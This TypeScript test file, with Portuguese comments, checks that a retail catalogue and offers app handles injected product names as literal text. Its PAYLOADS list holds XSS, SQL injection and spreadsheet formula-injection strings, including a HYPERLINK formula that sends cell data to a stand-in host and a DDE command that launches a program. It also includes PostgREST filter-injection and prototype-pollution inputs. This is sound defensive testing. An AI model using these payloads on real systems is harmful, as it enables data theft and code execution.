/**
 * Testes de segurança: payloads de injeção em nomes de produto e oferta.
 *
 * Nomes vêm de planilhas enviadas pelo usuário (catálogo e ofertas) e voltam
 * para a interface, para o filtro do PostgREST e para a planilha exportada ao
 * Clube. Os testes garantem que cada payload é tratado como texto literal.
 */
import assert from "node:assert/strict";
import test from "node:test";
import { readdirSync, readFileSync, statSync } from "node:fs";
import { join } from "node:path";
import * as XLSX from "xlsx";
import { lerPlanilha, gerarPlanilhaDoClube } from "../src/modules/planilhas/planilha";
import { processarLinhasOfertas } from "../src/modules/ofertas/processar-ofertas";
import {
  codigoExatoDaBusca,
  linhaParaProduto,
  termoBuscaCatalogo,
  type Produto,
} from "../src/modules/catalogo/catalogo";

const PAYLOADS = [
  `<script>alert(1)</script>`,
  `<img src=x onerror=alert(1)>`,
  `"><svg onload=alert(1)>`,
  `'; DROP TABLE products; --`,
  `1' OR '1'='1`,
  `=HYPERLINK("http://evil.example/?x="&A1,"clique")`,
  `+SUM(1+1)*cmd|' /C calc'!A0`,
  `-2+3`,
  `@SUM(1)`,
  `javascript:alert(1)`,
  `{{constructor.constructor('alert(1)')()}}`,
  `\u202Eexe.gnp`,
];

test("busca do catálogo remove a gramática do PostgREST do termo digitado", () => {
  // Vírgula acrescentaria condições; parênteses abririam grupos.
  const tentativa = termoBuscaCatalogo("leite,user_id.neq.00000000-0000-0000-0000-000000000000");
  assert.ok(!tentativa.includes(","));
  assert.equal(termoBuscaCatalogo("a),or(id.not.is.null"), "a or id.not.is.null");
  assert.equal(termoBuscaCatalogo('x" ,\\%*'), "x");
  assert.equal(termoBuscaCatalogo("  Coca   Cola 2L "), "Coca Cola 2L");
  assert.equal(termoBuscaCatalogo("a".repeat(500)).length, 120);
  for (const payload of PAYLOADS) {
    assert.doesNotMatch(termoBuscaCatalogo(payload), /[,()"\\%*]/, payload);
  }
});

test("busca por código exato só aceita dígitos", () => {
  for (const payload of [...PAYLOADS, "123,ean.neq.0", "1e3", "0x10"]) {
    assert.equal(codigoExatoDaBusca(termoBuscaCatalogo(payload)), "", payload);
  }
});

test("planilha com cabeçalho __proto__ não altera protótipos", async () => {
  const csv = "Ref;Produto;__proto__;constructor;EAN\nr;Leite 1L;veneno;x;7890000000001";
  const [linha] = await lerPlanilha(new File([csv], "catalogo.csv"), { preservarColunaA: true });
  assert.ok(linha);
  assert.equal(Object.getPrototypeOf(linha), Object.prototype);
  assert.equal(Object.prototype.hasOwnProperty.call(linha, "__proto__"), true);
  assert.equal(Object.getOwnPropertyDescriptor(linha, "__proto__")?.value, "veneno");
  assert.equal(({} as Record<string, unknown>)["veneno"], undefined);
  assert.equal(linha["Produto"], "Leite 1L");
});

test("planilha de ofertas preserva payloads como texto literal", async () => {
  // CSV corretamente escapado, como um editor de planilhas gravaria.
  const campo = (p: string) => `"${p.replace(/"/g, '""')}"`;
  const csv = ["Ref;PRODUTO;OFERTA;CLUBE", ...PAYLOADS.map((p) => `r;${campo(p)};5,99;4,99`)].join(
    "\n",
  );
  const linhas = await lerPlanilha(new File([csv], "ofertas.csv"));
  assert.deepEqual(
    linhas.map((l) => String(l["PRODUTO"])),
    PAYLOADS,
  );
});

const produto = (id: string, description: string): Produto => ({
  id,
  description,
  ean: "789000000" + id.padStart(4, "0"),
  internal_code: null,
  promotion_code: null,
  unit: "UN",
  unit_price: null,
  cost: null,
  category: null,
  image_url: null,
});

test("cruzamento de ofertas trata payloads como nome comum, sem exceção", () => {
  const catalogo = [produto("1", "Coca Cola 2L"), produto("2", PAYLOADS[0]!)];
  const ofertas = processarLinhasOfertas(
    PAYLOADS.map((PRODUTO) => ({ PRODUTO, OFERTA: 5.99, CLUBE: 4.99 })),
    catalogo,
  );
  assert.equal(ofertas.length, PAYLOADS.length);
  assert.deepEqual(
    ofertas.map((o) => o.nome),
    PAYLOADS,
  );
  // Um payload nunca casa por "curinga" com produtos sem relação.
  const sql = ofertas.find((o) => o.nome.includes("DROP TABLE"))!;
  assert.ok(!sql.codigos.includes(catalogo[0]!.ean!));
});

test("importação do catálogo guarda payloads como descrição literal", () => {
  for (const payload of PAYLOADS) {
    const item = linhaParaProduto({ Código: "7890000000001", Descrição: payload }, "BEBIDAS");
    assert.ok(item, payload);
    assert.equal(item.description, payload.trim());
  }
});

test("planilha do Clube exporta payloads de fórmula como texto, nunca como fórmula", () => {
  const conteudo = gerarPlanilhaDoClube(
    PAYLOADS.map((name) => ({
      name,
      price: 5.99,
      promotionalPrice: 4.99,
      limit: 3,
      imageUrl: "",
      code: "7890000000001",
      codeType: "EAN" as const,
      unidade: "Unidade" as const,
    })),
    { carrossel: "Ofertas", ativarEm: "2026-12-08", inativarEm: "2026-12-15" },
  );
  const livro = XLSX.read(conteudo, { type: "array", cellFormula: true });
  const aba = livro.Sheets[livro.SheetNames[0]!]!;
  PAYLOADS.forEach((payload, indice) => {
    const celula = aba[`A${indice + 2}`] as XLSX.CellObject;
    assert.equal(celula.t, "s", payload);
    assert.equal(celula.v, payload);
    assert.equal(celula.f, undefined, `fórmula em ${payload}`);
  });
  for (const endereco of Object.keys(aba).filter((k) => !k.startsWith("!"))) {
    assert.equal((aba[endereco] as XLSX.CellObject).f, undefined, endereco);
  }
});

function arquivosFonte(dir: string): string[] {
  return readdirSync(dir).flatMap((nome) => {
    const caminho = join(dir, nome);
    if (statSync(caminho).isDirectory()) return arquivosFonte(caminho);
    return /\.(ts|tsx)$/.test(nome) && nome !== "routeTree.gen.ts" ? [caminho] : [];
  });
}

test("código-fonte não usa sinks de XSS ou execução dinâmica", () => {
  const proibidos = [
    /dangerouslySetInnerHTML/,
    /\.innerHTML\s*=/,
    /\.outerHTML\s*=/,
    /insertAdjacentHTML/,
    /document\.write\(/,
    /\beval\(/,
    /new Function\(/,
  ];
  const achados = arquivosFonte(join(import.meta.dirname, "../src")).flatMap((arquivo) => {
    const texto = readFileSync(arquivo, "utf8");
    return proibidos.filter((re) => re.test(texto)).map((re) => `${arquivo}: ${re}`);
  });
  assert.deepEqual(achados, []);
});
